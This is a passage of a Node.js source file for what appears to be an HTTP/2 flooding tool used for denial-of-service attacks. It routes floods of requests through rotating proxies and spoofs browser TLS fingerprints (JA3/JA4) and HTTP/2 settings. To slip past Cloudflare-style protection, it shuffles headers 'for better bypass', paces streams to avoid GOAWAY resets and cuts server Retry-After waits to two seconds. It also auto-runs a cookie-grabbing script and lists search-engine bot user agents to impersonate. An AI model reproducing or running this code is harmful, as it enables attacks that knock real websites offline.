        tlsConn.on("error", () => { global.__dialing = false; try { tlsConn.destroy(); } catch (_) {} try { connection.destroy(); } catch (_) {} releaseConn(); });

        tlsConn.allowHalfOpen = true;
        tlsConn.setNoDelay(true);
        tlsConn.setKeepAlive(true, 60 * 10000);
        tlsConn.setMaxListeners(0);
        
        let hpack = new HPACK();

        // Get HTTP/2 session options based on browser and client hello data
        const http2SessionOptions = createHttp2SessionOptions(browser, clientHelloData);

        const client = http2.connect(parsedTarget.href, {
           protocol: "https:",
           settings: settingsObj, // Use object format for initial connect
           createConnection: () => tlsConn,
           // [DIRECT] di mode direct `connection` masih socket TCP mentah;
           // menyerahkannya sebagai `socket` membuat http2 menulis frame tanpa
           // TLS. Jalur proxy tetap memakai `socket` seperti perilaku lama.
           ...(useDirect ? {} : { socket: connection }),
           ...(process.env.FLOODER_KEEPALIVE === 'true' ? { keepAlive: true, keepAliveMsecs: 1000 } : {}),
           // Include all client fingerprinting data
           fingerprint: clientHelloData,
           ja3String: clientHelloData.ja3.ja3,
           ja3Hash: clientHelloData.ja3.ja3_hash,
           ja4: clientHelloData.ja4.ja4,
           ja4String: clientHelloData.ja4.ja4,
           ja4Hash: clientHelloData.ja4.ja4_hash,
           // Include plugin information
           plugins: clientHelloData.plugins,
           // Add HTTP/2 specific session options
           ...http2SessionOptions
        });

        client.on("close", () => { global.__dialing = false; });

        // Apply transformed settings directly
        const settingsFrame = Object.fromEntries(settings);
        client.settings(settingsFrame);

        client.setMaxListeners(0);

        // เพิ่มการปรับค่าหน้าต่าง HTTP/2 แบบไดนามิก
        const updateWindow = () => {
            if (cluster.isWorker && process.env.FLOODER_DEBUG) console.log(`[dbg] ${proxyIP} frames=${idleFrames} conns=${activeConns} closed=${sessionsClosed}`);
            // สุ่มขนาดหน้าต่าง HTTP/2 เพื่อให้ดูเป็นธรรมชาติ
            const windowSize = Math.floor(Math.random() * (20000000 - 15000000 + 1)) + 15000000;
            try {
                if (client && !client.destroyed) {
                    // Create a settings update for the window size using official identifiers
                    const dynamicSettings = {};
                    dynamicSettings[HTTP2_SETTINGS.INITIAL_WINDOW_SIZE] = windowSize;
                    
                    const windowSize = Math.floor(Math.random() * 10000000) + 5000000;
                    client.setLocalWindowSize(windowSize);
                }
            } catch (e) {
                // Ignore errors
            }
        };
        
        // อัพเดทขนาดหน้าต่างทุก 5-10 วินาที
        const updateWindowInterval = setInterval(updateWindow, Math.floor(Math.random() * 5000) + 5000);
        let IntervalAttack = null;

        let lastActivity = Date.now();
        let sessionStreams = 0;
        // CF sends GOAWAY 11 (ENHANCE_YOUR_CALM) after ~50-70 streams on a session,
        // so the client must recycle the session proactively instead of letting it
        // die with pending streams (those then never report and rps collapses).
        const MAX_STREAMS_PER_SESSION = Math.max(0, parseInt(process.env.FLOODER_MAX_STREAMS_PER_SESSION || "0", 10) || 0);
        const SESSION_MAX_AGE_MS = Math.max(0, parseInt(process.env.FLOODER_SESSION_MAX_AGE_MS || "0", 10) || 0);
        if (SESSION_MAX_AGE_MS > 0) {
            const ageTimer = setTimeout(() => {
                if (!closedOnce && !client.destroyed) {
                    try { client.close(); } catch (_) {}
                }
            }, SESSION_MAX_AGE_MS);
            client.on("close", () => clearTimeout(ageTimer));
        }
        let idleFrames = 0;
        let sessResp = 0;
        let sessPending = 0;
        let sessionsClosed = 0;
        let closedOnce = false;
        const closeSession = () => {
            if (closedOnce) return;
            closedOnce = true;
            if (IntervalAttack) { clearInterval(IntervalAttack); IntervalAttack = null; }
            clearInterval(updateWindowInterval);
            releaseConn();
        };
        client.on("close", () => {
            sessionsClosed++;
            closeSession();
            if (cluster.isWorker && process.env.FLOODER_DEBUG) console.log(`[dbg] close ${proxyIP} goaway=${client.lastGoawayCode} frames=${idleFrames} streams=${sessionStreams} resp=${sessResp} pending=${sessPending}`);
            try { client.destroy(); } catch (_) {}
            try { connection.destroy(); } catch (_) {}
        });
        client.on("error", (e) => {
            global.__errCount = global.__errCount || {};
            const ek = (e && e.code) || 'none'; global.__errCount[ek] = (global.__errCount[ek] || 0) + 1;
            if (cluster.isWorker && process.env.FLOODER_DEBUG) console.log(`[dbg] err ${proxyIP} ${e.code || ''} ${e.message || ''}`);
            closeSession();
            if (e && e.code !== 'ERR_HTTP2_GOAWAY_SESSION' && e.code !== 'ERR_HTTP2_STREAM_ERROR' && e.code !== 'ERR_HTTP2_STREAM_CANCEL') stats.errors++;
            try { client.destroy(); } catch (_) {}
            try { connection.destroy(); } catch (_) {}
        });
        client.on("goaway", (code) => {
            client.lastGoawayCode = code;
            global.__goawayCount = global.__goawayCount || {};
            global.__goawayCount[code] = (global.__goawayCount[code] || 0) + 1;
            closeSession();
            // Let pending streams drain (CF promises they are still answered),
            // then tear the socket down.
            try { client.close(); } catch (_) {}
            setTimeout(() => { try { client.destroy(); } catch (_) {} }, 1500);
        });
        client.on("connect", () => {
            global.__dialing = false;
            lastActivity = Date.now();
            // Idle watchdog: if no frames arrive for 8s the session is dead
            const IDLE_MS = Math.max(1000, parseInt(process.env.FLOODER_IDLE_MS || "5000", 10) || 5000);
            const idleWatch = setInterval(() => {
                if (Date.now() - lastActivity > IDLE_MS) {
                    clearInterval(idleWatch);
                    if (cluster.isWorker && process.env.FLOODER_DEBUG) console.log(`[dbg-idle] kill ${proxyIP} idle=${Date.now() - lastActivity}ms streams=${sessionStreams} resp=${sessResp} pending=${sessPending} frames=${idleFrames} closed=${closedOnce}`);
                    closeSession();
                    try { client.destroy(); } catch (_) {}
                }
            }, 1000);
            client.on("close", () => clearInterval(idleWatch));
            client.on("frame", () => { lastActivity = Date.now(); idleFrames++; });
            const MAX_PENDING = Math.max(1, parseInt(process.env.FLOODER_MAX_PENDING || "8", 10) || 8);
            IntervalAttack = setInterval(() => {
                // Pace by outstanding streams: a 550ms tick with Rate=10 without
                // any cap pushes 50-70 streams before the first responses land,
                // which makes CF answer GOAWAY 11 and kills the session.
                const room = MAX_PENDING - sessPending;
                const burst = Math.min(args.Rate, Math.max(0, room));
                for (let i = 0; i < burst; i++) {
                    // Generate fresh browser-specific headers for each request
                    const dynamicHeaders = generateHeaders(browser, parsedTarget);
                    applyCustomHeaders(dynamicHeaders);
                    if (cluster.isWorker && process.env.FLOODER_DEBUG && !global.__hdrDumped) {
                        global.__hdrDumped = true;
                        console.log("[dbg-hdr] " + JSON.stringify(dynamicHeaders));
                    }
                    
                    // Shuffle headers for better bypass
                    const shuffledHeaders = shuffleObject({
                        ...dynamicHeaders,
                        ...(Math.random() < 0.5 ? {"Cache-Control": "max-age=0"} : {}),
                    });
                    
                    // กำหนดค่า priority สำหรับ request
                    const priority = {
                        exclusive: Math.random() < 0.5,
                        parent: Math.floor(Math.random() * 3),
                        weight: Math.floor(Math.random() * 256)
                    };
                    
                    // Occasionally update settings via built-in http2 state machine
                    if (Math.random() < 0.1) {
                        const dynamicSettings = {
                            [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: Math.floor(Math.random() * 10000000) + 5000000,
                            [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: Math.floor(Math.random() * 1000) + 100,
                        };
                        try { client.settings(dynamicSettings); } catch (_) {}
                    }
                    
                    global.__streamsSent = (global.__streamsSent || 0) + 1;
                    sessionStreams++;
                    sessPending++;
                    if (MAX_STREAMS_PER_SESSION > 0 && sessionStreams >= MAX_STREAMS_PER_SESSION) {
                        try { client.close(); } catch (_) {}
                        setTimeout(() => { try { client.destroy(); } catch (_) {} }, 300);
                        break;
                    }
                    // Send a request with dynamic stream priority
                    if (client.destroyed || client.closed) break;
                    lastActivity = Date.now();
                    let request;
                    try {
                        if (cluster.isWorker && process.env.FLOODER_DEBUG && !global.__reqDump) { global.__reqDump = true; console.log("[dbg-req] " + JSON.stringify(shuffledHeaders)); }
                        request = client.request(shuffledHeaders, process.env.FLOODER_NOPRIO === 'true' ? {} : { priority });
                    } catch (e) {
                        try { client.destroy(); } catch (_) {}
                        break;
                    }
                    
                    // Use HPACK encoding for better header compression and more realistic traffic
                    try {
                        const packed = Buffer.concat([
                            Buffer.from([0x80, 0, 0, 0, 0xFF]),
                            hpack.encode(shuffledHeaders)
                        ]);
                        
                        // Random streamId on the wire corrupts the H2 stream
                        // state machine (node already opened request.stream.id),
                        // so only the real stream id is used.
                        const streamId = request.stream ? request.stream.id : 1;

                        // Determine appropriate flags
                        // 0x1 = END_STREAM, 0x4 = END_HEADERS, 0x20 = PRIORITY
                        const flags = 0x1 | 0x4;

                        const headerFrame = createHTTP2Frame(
                            HTTP2_FRAME_TYPES.HEADERS,
                            flags,
                            streamId,
                            packed
                        );

                        // client.request() already wrote its own HEADERS frame;
                        // a second one on the same stream desyncs CF (GOAWAY 11).
                        // Keep the raw write opt-in for experiments.
                        if (process.env.FLOODER_RAW_HEADERS === 'true' && Math.random() < 0.7) {
                            client.socket.write(headerFrame);
                        }
                    } catch (e) {
                        // If HPACK encoding fails, continue with normal request
                    }

                    // Ensure a stuck stream is always released
                    request.setTimeout(8000, () => {
                        try { request.close(); } catch (_) {}
                        try { request.destroy(); } catch (_) {}
                    });

                    // Add response handler with status code tracking
                    request.on("response", (headers, flags) => {
                        const statusCode = headers[":status"];
                        sessPending--; sessResp++;
                        if (cluster.isWorker && process.env.FLOODER_DEBUG && statusCode === 403 && !global.__403Dump) { global.__403Dump = true; console.log("[dbg-403] " + JSON.stringify(headers)); }
                        
                        // Check for retry-after header (case insensitive check)
                        const retryAfterHeader = Object.keys(headers).find(
                            h => h.toLowerCase() === "retry-after"
                        );
                        
                        // Always enforce retry period for 429 responses even if no Retry-After header
                        if (statusCode === 429 || statusCode === "429") {
                            if (retryAfterHeader && headers[retryAfterHeader]) {
                                setProxyRetryAfter(proxyIP, headers[retryAfterHeader]);
                            } else {
                                // If no Retry-After header but got 429, use default minimum wait time
                                setProxyRetryAfter(proxyIP, "5");
                                if (options.debug) {
                                    console.log(`\x1b[36m[DEBUG]\x1b[0m 429 response without Retry-After header, using default wait`);
                                }
                            }
                        } else if (retryAfterHeader && headers[retryAfterHeader]) {
                            // For other status codes, still respect any Retry-After header sent
                            setProxyRetryAfter(proxyIP, headers[retryAfterHeader]);
                        }
                        
                        // Adjust auto rate limit based on response
                        if (options.autoratelimit) {
                            adjustAutoRateLimit(proxyIP, statusCode);
                        }
                        
                        lastActivity = Date.now();
                        // Track status code in local worker process
                        if (!stats.statusCodes[statusCode]) {
                          stats.statusCodes[statusCode] = 0;
                        }
                        stats.statusCodes[statusCode]++;
                        
                        // Send status code to master process
                        if (cluster.isWorker) {
                          try {
                            process.send({ 
                              type: 'status_code', 
                              code: statusCode 
                            });
                          } catch (e) {
                            // Ignore IPC channel closed errors
                          }
                        }
                        
                        // Debug headers - save successful (200) and blocked (403) requests
                        if (options.debug && (statusCode === '200' || statusCode === '403' || statusCode === 200 || statusCode === 403)) {
                            // Save request headers for debugging
                            saveDebugHeaders(String(statusCode), shuffledHeaders, parsedTarget.href);
                        }
                        
                        request.close();
                        request.destroy();
                        return;
                    });
                    
                    request.on("error", () => {
                        sessPending--;
                        try { request.close(); } catch (_) {}
                        try { request.destroy(); } catch (_) {}
                    });

                    try {
                        request.end();
                    } catch (e) {
                        try { request.close(); } catch (_) {}
                        try { request.destroy(); } catch (_) {}
                        break;
                    }
                }
            }, 550); 
        });

        client.on("frameError", () => {
            try { client.destroy(); } catch (_) {}
        });
        client.on("timeout", () => {
            try { client.destroy(); } catch (_) {}
        });
    });
}

// Safe error handling
process.on('uncaughtException', error => {
  stats.errors++;
  // Report error to master process
  if (cluster.isWorker) {
    try {
      process.send({
        type: 'error'
      });
    } catch (e) {
      // Ignore IPC channel closed errors
    }
  }
});
process.on('unhandledRejection', error => {
  stats.errors++;
  // Report error to master process
  if (cluster.isWorker) {
    try {
      process.send({
        type: 'error'
      });
    } catch (e) {
      // Ignore IPC channel closed errors
    }
  }
});

// Add debug log if DEBUG env var is set
if (process.env.DEBUG) {
  console.log(`[DEBUG] Browser configurations loaded: ${browsers.join(", ")}`);
  console.log(`[DEBUG] Proxy count: ${proxies.length}`);
}

// Add a new function to create HTTP/2 frame packets
const createHTTP2Frame = (type, flags, streamId, payload) => {
    // Frame format: Length (24 bits) + Type (8 bits) + Flags (8 bits) + Reserved (1 bit) + Stream Identifier (31 bits) + Frame Payload
    const frame = Buffer.alloc(9 + payload.length);
    
    // Length: 24 bits
    frame.writeUInt8((payload.length >> 16) & 0xFF, 0);
    frame.writeUInt8((payload.length >> 8) & 0xFF, 1);
    frame.writeUInt8(payload.length & 0xFF, 2);
    
    // Type: 8 bits
    frame.writeUInt8(type, 3);
    
    // Flags: 8 bits
    frame.writeUInt8(flags, 4);
    
    // Stream Identifier: 31 bits (ignoring reserved bit)
    frame.writeUInt32BE(streamId & 0x7FFFFFFF, 5);
    
    // Frame Payload
    payload.copy(frame, 9);
    
    return frame;
};

// Function to create a SETTINGS frame
const createSettingsFrame = (settings, flags = 0) => {
    // Calculate payload size: 6 bytes per setting
    const numSettings = Object.keys(settings).length;
    const payload = Buffer.alloc(numSettings * 6);
    
    let offset = 0;
    for (const [id, value] of Object.entries(settings)) {
        // Each setting is a 16-bit identifier and a 32-bit value
        payload.writeUInt16BE(Number(id), offset);
        payload.writeUInt32BE(Number(value), offset + 2);
        offset += 6;
    }
    
    return createHTTP2Frame(HTTP2_FRAME_TYPES.SETTINGS, flags, 0, payload);
};

// Function to create a WINDOW_UPDATE frame
const createWindowUpdateFrame = (streamId, windowSizeIncrement) => {
    const payload = Buffer.alloc(4);
    payload.writeUInt32BE(windowSizeIncrement & 0x7FFFFFFF, 0);
    return createHTTP2Frame(HTTP2_FRAME_TYPES.WINDOW_UPDATE, 0, streamId, payload);
};

// Function to create a random HTTP/2 frame for obfuscation
const createRandomFrame = () => {
    const frameTypes = [
        HTTP2_FRAME_TYPES.PING,
        HTTP2_FRAME_TYPES.WINDOW_UPDATE,
        HTTP2_FRAME_TYPES.SETTINGS
    ];
    
    const type = frameTypes[Math.floor(Math.random() * frameTypes.length)];
    let payload;
    let streamId = 0;
    
    switch (type) {
        case HTTP2_FRAME_TYPES.PING:
            payload = crypto.randomBytes(8);
            break;
        case HTTP2_FRAME_TYPES.WINDOW_UPDATE:
            payload = Buffer.alloc(4);
            streamId = Math.floor(Math.random() * 10) + 1;
            payload.writeUInt32BE(Math.floor(Math.random() * 10000000) + 1000000, 0);
            break;
        case HTTP2_FRAME_TYPES.SETTINGS:
            payload = Buffer.alloc(6);
            payload.writeUInt16BE(HTTP2_SETTINGS.INITIAL_WINDOW_SIZE, 0);
            payload.writeUInt32BE(Math.floor(Math.random() * 10000000) + 1000000, 2);
            break;
        default:
            payload = Buffer.alloc(0);
    }
    
    return createHTTP2Frame(type, 0, streamId, payload);
};

// Add config function to include plugin data in HTTP/2 connection
function createHttp2SessionOptions(browser, clientHello) {
    // Get all settings from browser profile and HTTP2_SETTINGS_DEFAULTS
    const browserSettings = h2Settings(browser);
    const defaultSettings = { ...HTTP2_SETTINGS_DEFAULTS };
    
    // Base session options that all browsers support
    const baseSessionOptions = {
        maxSessionMemory: 10000, // Higher memory allowance for modern browsers
        maxDeflateDynamicTableSize: 4294967295,
        maxOutstandingPings: 10,
        maxHeaderPairs: 128,
        maxOutstandingSettings: 1000,
        maxReservedRemoteStreams: 200,
        peerMaxConcurrentStreams: browserSettings.SETTINGS_MAX_CONCURRENT_STREAMS || defaultSettings[HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS],
        paddingStrategy: 0,
        maxHeaderListSize: browserSettings.SETTINGS_MAX_HEADER_LIST_SIZE || defaultSettings[HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE],
        maxFrameSize: browserSettings.SETTINGS_MAX_FRAME_SIZE || defaultSettings[HTTP2_SETTINGS.MAX_FRAME_SIZE],
        maxConcurrentStreams: browserSettings.SETTINGS_MAX_CONCURRENT_STREAMS || defaultSettings[HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS],
        headerTableSize: browserSettings.SETTINGS_HEADER_TABLE_SIZE || defaultSettings[HTTP2_SETTINGS.HEADER_TABLE_SIZE],
        // Http2 extended settings
        enableConnectProtocol: (browserSettings.SETTINGS_ENABLE_CONNECT_PROTOCOL === 1) || (defaultSettings[HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL] === 1),
        enablePush: (browserSettings.SETTINGS_ENABLE_PUSH === 1) || (defaultSettings[HTTP2_SETTINGS.ENABLE_PUSH] === 1),
        enableUserAgentHeader: false // Don't add automatic UA header
    };
    
    // Add plugin-specific settings to HTTP/2 session if plugins are present
    if (clientHello.plugins && clientHello.plugins.count > 0) {
        // Calculate dynamic connection values based on plugins
        const pluginCount = clientHello.plugins.count;
        
        // Update values based on plugin count to mimic how browsers with plugins behave
        return {
            ...baseSessionOptions,
            maxSessionMemory: baseSessionOptions.maxSessionMemory + (pluginCount * 100),
            maxReservedRemoteStreams: baseSessionOptions.maxReservedRemoteStreams + (pluginCount * 2),
            peerMaxConcurrentStreams: Math.min(pluginCount * 50 + baseSessionOptions.peerMaxConcurrentStreams, 500),
            paddingStrategy: pluginCount > 2 ? 1 : 0,
            // Additional options for browsers with plugins
            autoDecompressData: true,
            initialWindowSize: browserSettings.SETTINGS_INITIAL_WINDOW_SIZE || defaultSettings[HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]
        };
    }
    
    // Return options with browser-specific customizations
    if (browser === 'chrome') {
        return {
            ...baseSessionOptions,
            maxSessionMemory: 15000, // Chrome uses higher memory limits
            initialWindowSize: browserSettings.SETTINGS_INITIAL_WINDOW_SIZE || 6291456,
            maxHeaderListSize: browserSettings.SETTINGS_MAX_HEADER_LIST_SIZE || 262144
        };
    } else if (browser === 'mobileChrome') {
        return {
            ...baseSessionOptions,
            maxSessionMemory: 6000, // Mobile Chrome uses lower memory limits
            initialWindowSize: browserSettings.SETTINGS_INITIAL_WINDOW_SIZE || 1048576,
            maxHeaderListSize: browserSettings.SETTINGS_MAX_HEADER_LIST_SIZE || 131072
        };
    } else if (browser === 'edge') {
        return {
            ...baseSessionOptions,
            maxSessionMemory: 14000,
            initialWindowSize: browserSettings.SETTINGS_INITIAL_WINDOW_SIZE || 6291456,
            maxHeaderListSize: browserSettings.SETTINGS_MAX_HEADER_LIST_SIZE || 262144
        };
    } else { // Firefox
        return {
            ...baseSessionOptions,
            maxSessionMemory: 8000,
            initialWindowSize: browserSettings.SETTINGS_INITIAL_WINDOW_SIZE || 131072,
            maxHeaderListSize: browserSettings.SETTINGS_MAX_HEADER_LIST_SIZE || 65536
        };
    }
}

function applyCustomHeaders(h) {
    if (options.ua && !(options.headers && Object.keys(options.headers).some(k => k.toLowerCase() === 'user-agent'))) {
        h['user-agent'] = options.ua;
    }
    if (options.headers) {
        const lower = {};
        for (const [k, v] of Object.entries(h)) lower[k.toLowerCase()] = k;
        for (const [k, v] of Object.entries(options.headers)) {
            const lk = k.toLowerCase();
            if (lk.startsWith(':')) { h[lk] = v; continue; }
            if (lk === 'sec-ch-ua-platform' || lk === 'sec-ch-ua-mobile') {
                if (lower[lk] && lower[lk] !== lk) delete h[lower[lk]];
                h[lk] = v;
                lower[lk] = lk;
                continue;
            }
            if (lower[lk] && lower[lk] !== lk) delete h[lower[lk]];
            h[k] = v;
            lower[lk] = lk;
        }
    }
    return h;
}

// Function to execute getcookie.js and wait for it to complete
function runGetCookieScript(targetUrl) {
    if (process.env.FLOODER_NO_GETCOOKIE === 'true') { console.log(`\x1b[36m[INFO]\x1b[0m Skipping getcookie.js (FLOODER_NO_GETCOOKIE=true)`); return Promise.resolve(false); }
    return new Promise((resolve) => {
        console.log(`\x1b[36m[INFO]\x1b[0m Automatically running getcookie.js for ${targetUrl}...`);
        
        // Create the command to run getcookie.js
        const command = `node ./getcookie.js ${targetUrl} --proxy http.txt`;
        
        // Execute the command
        const childProcess = exec(command, (error, stdout, stderr) => {
            if (error) {
                console.log(`\x1b[31m[ERROR]\x1b[0m getcookie.js execution failed: ${error.message}`);
                resolve(false);
                return;
            }
            
            if (stderr) {
                console.log(`\x1b[33m[WARNING]\x1b[0m getcookie.js stderr: ${stderr}`);
            }
            
            // Check if cookies were saved successfully
            if (stdout.includes('Cookies saved to file:')) {
                console.log(`\x1b[32m[SUCCESS]\x1b[0m getcookie.js completed successfully`);
                resolve(true);
            } else {
                console.log(`\x1b[33m[WARNING]\x1b[0m getcookie.js did not save cookies`);
                resolve(false);
            }
        });
        
        // Forward stdout and stderr to console in real-time
        childProcess.stdout.on('data', (data) => {
            process.stdout.write(data);
        });
        
        childProcess.stderr.on('data', (data) => {
            process.stderr.write(data);
        });
    });
}

// Bot User-Agent strings
const botUserAgents = [
    "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
    "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
    "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
    "Mozilla/5.0 (compatible; Baiduspider-render/2.0; +http://www.baidu.com/search/spider.html)",
    "Mozilla/5.0 (compatible; Baiduspider-image/2.0; +http://www.baidu.com/search/spider.html)",
];

// Add global tracking for rate limiting and retry-after
const proxyStats = {};

// Function to track requests per proxy IP
function trackProxyRequest(proxyIP) {
    if (!proxyStats[proxyIP]) {
        proxyStats[proxyIP] = {
            requests: 0,
            retryAfter: 0,
            lastRequestTime: 0,
            autoRateLimit: AUTO_RATE_LIMIT_DEFAULT, // Add auto rate limit field
            successCount: 0,
            errorCount: 0
        };
    }
    proxyStats[proxyIP].requests++;
    proxyStats[proxyIP].lastRequestTime = Date.now();
    return proxyStats[proxyIP].requests;
}

// Function to check if a proxy has reached its rate limit (with auto rate limit support)
function isProxyRateLimited(proxyIP) {
    if (!proxyStats[proxyIP]) return false;
    
    if (options.autoratelimit) {
        // Use dynamic rate limit if auto rate limit is enabled
        return proxyStats[proxyIP].requests >= proxyStats[proxyIP].autoRateLimit;
    } else if (options.ratelimit) {
        // Use static rate limit if manual rate limit is specified
        return proxyStats[proxyIP].requests >= options.ratelimit;
    }
    
    return false;
}

// New function to adjust auto rate limit based on responses
function adjustAutoRateLimit(proxyIP, statusCode) {
    if (!options.autoratelimit || !proxyStats[proxyIP]) return;
    
    // Get current auto rate limit
    let currentLimit = proxyStats[proxyIP].autoRateLimit;
    
    // Track success/error
    if (statusCode >= 200 && statusCode < 400) {
        // Success: 2xx, 3xx status codes
        proxyStats[proxyIP].successCount++;
        
        // Increase limit on every 5 successful requests
        if (proxyStats[proxyIP].successCount % 5 === 0) {
            currentLimit = Math.ceil(currentLimit * AUTO_RATE_LIMIT_INCREASE);
        }
    } else if (statusCode >= 400) {
        // Error: 4xx, 5xx status codes
        proxyStats[proxyIP].errorCount++;
        
        // Reduce limit on error
        currentLimit = Math.max(AUTO_RATE_LIMIT_MIN, Math.floor(currentLimit * AUTO_RATE_LIMIT_DECREASE));
    }
    
    // Update the auto rate limit
    proxyStats[proxyIP].autoRateLimit = currentLimit;
}

// Function to set retry-after for a proxy
function setProxyRetryAfter(proxyIP, retryAfterValue) {
    if (!proxyStats[proxyIP]) {
        proxyStats[proxyIP] = {
            requests: 0,
            retryAfter: 0,
            lastRequestTime: 0,
            autoRateLimit: AUTO_RATE_LIMIT_DEFAULT, // Add auto rate limit field
            successCount: 0,
            errorCount: 0
        };
    }
    
    // Parse retry-after value (could be seconds or HTTP date)
    let retryAfterSeconds = 0;
    
    if (!isNaN(retryAfterValue)) {
        // If it's a number, use it directly
        retryAfterSeconds = parseInt(retryAfterValue);
    } else {
        // If it's a HTTP date, calculate seconds until that date
        try {
            const retryDate = new Date(retryAfterValue);
            retryAfterSeconds = Math.max(0, Math.floor((retryDate - new Date()) / 1000));
        } catch (e) {
            // If parsing fails, default to 1 second
            retryAfterSeconds = 1;
        }
    }
    
    // Enforce a minimum retry time of 3 seconds, even if server says 0
    const MIN_RETRY_SECONDS = 3;
    retryAfterSeconds = Math.max(retryAfterSeconds, MIN_RETRY_SECONDS);
    
    // Set the retry-after timestamp (current time + seconds to wait)
    const RA_CAP_S = Math.max(0, parseInt(process.env.FLOODER_RETRY_AFTER_CAP_S || "2", 10) || 0);
    if (retryAfterSeconds > RA_CAP_S) retryAfterSeconds = RA_CAP_S;
    proxyStats[proxyIP].retryAfter = Date.now() + (retryAfterSeconds * 1000);
    
    // Log retry-after status for debugging when enabled
    if (options.debug) {
        console.log(`\x1b[36m[DEBUG]\x1b[0m Proxy ${proxyIP} set to wait for ${retryAfterSeconds}s after 429 response`);
    }
    
    // Increment total retry-afters counter (only for worker processes)
    if (cluster.isWorker) {
        try {
            process.send({
                type: 'retry_after',
                value: 1
            });
        } catch (e) {
            // Ignore IPC channel closed errors
        }
    }
}

// Function to check if a proxy is in retry-after waiting period
function isProxyInRetryWait(proxyIP) {
    if (!proxyStats[proxyIP]) return false;
    
    // Check if current time is before the retry timestamp
    const isWaiting = Date.now() < proxyStats[proxyIP].retryAfter;
    
    // If this proxy was waiting but now released, log it if debug is enabled
    if (!isWaiting && proxyStats[proxyIP].retryAfter > 0 && options.debug) {
        const waitTime = Math.round((proxyStats[proxyIP].retryAfter - proxyStats[proxyIP].lastRequestTime) / 1000);
        console.log(`\x1b[36m[DEBUG]\x1b[0m Proxy ${proxyIP} released after waiting ${waitTime}s`);
        // Reset retryAfter to avoid logging again
        if (!isWaiting) proxyStats[proxyIP].retryAfter = 0;
    }
    
    return isWaiting;
}

// Function to get next available proxy
function getNextAvailableProxy() {
    // Filter available proxies (not rate-limited and not in retry-wait)
    let availableProxies = proxies.filter(proxy => {
        const proxyIP = proxy.split(":")[0];
        return !isProxyRateLimited(proxyIP) && !isProxyInRetryWait(proxyIP);
    });
    
    // If no available proxies, return random one (will be managed in the flooder logic)
    if (availableProxies.length === 0) {
        return randomElement(proxies);
    }
    
    // Return random available proxy
    return randomElement(availableProxies);
}
